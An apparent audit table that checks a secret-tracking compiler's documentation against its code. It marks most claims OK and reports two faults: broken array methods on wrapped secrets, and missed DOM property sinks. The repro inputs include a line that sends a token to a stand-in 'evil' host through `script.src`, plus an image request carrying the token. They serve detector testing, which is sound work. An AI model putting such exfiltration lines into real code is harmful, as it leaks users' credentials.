## docs/secrets.md

Non-OK: 2

| claim | where in code | verdict | note |
|---|---|---|---|
| The sink codes and severities: 8 errors, `QX-SECRET-ESCAPES-UNCHECKED` a warning (error with `--strict-secrets`), `QX-SECRET-REVEALED` info (:23-24, :49-64) | compiler/src/diagnostics.ts:160-169; CLI `check --strict-secrets` | OK | |
| A flow is reported with its path, e.g. `card → build() → payload → fetch()` (:46-47) | `qat check` on scratch-D/sec | OK | Output: `QX-SECRET-TO-SERVER \`token → build() → fetch()\``, `token → x → fetch()` (through a module variable), `token → t → fetch()` (through `.then`), `token → m → fetch()` (through a Map), `token → <a href>` (IN-URL), `token → console.log()` (LOGGED), `token → localStorage.setItem()` (IN-STORAGE), `token → document.cookie`, `new WebSocket()`, `window.open()`, `location.href`. |
| Markup may show it: `{token}`, `title={token}` (:44) | scratch-D/sec/src/t.qx: no diagnostic for these | OK | |
| Run time: prints/serializes/spreads as `[secret]`; `JSON.stringify({ card })` → `'{"card":"[secret]"}'`; `reveal(card).number` (:82, :90-97) | qat/src/secret.ts:29-33; scratch-D/secret.mjs | OK | Output matches: `{"card":"[secret]"}`, `4111 1111 1111 1111`, `x[secret]`. |
| "What you read from it is the value's own: `s.length`, `s.title`, `s.map(…)`" (:81) | secret.ts:29 Proxy over the handler object `H` with no `has` trap | WRONG | Array methods that check `HasProperty` see none of the elements. Repro (scratch-D/secret-array.mjs): `secret([1,2,3]).map(x => x*2)` → `[ <3 empty items> ]`; `forEach` calls its callback 0 times; `filter(() => true)` → `[]`. Only `length`, `find` and `includes` work. |
| Verification "does not miss one" (:75); `src`/`href` are QX-SECRET-IN-URL sinks (:55) | `qat check` on scratch-D/sec/src/more.js | WRONG | No diagnostic at all for `const img = new Image(); img.src = '/i?' + token` (a request carrying the secret) or for `script.src = 'https://evil/?' + token`. `a.href = '/y/' + token` is reported only as `QX-SECRET-ESCAPES-UNCHECKED` (a warning, via `document.body.append`), not as IN-URL. DOM property sinks set from plain JS are missed. |
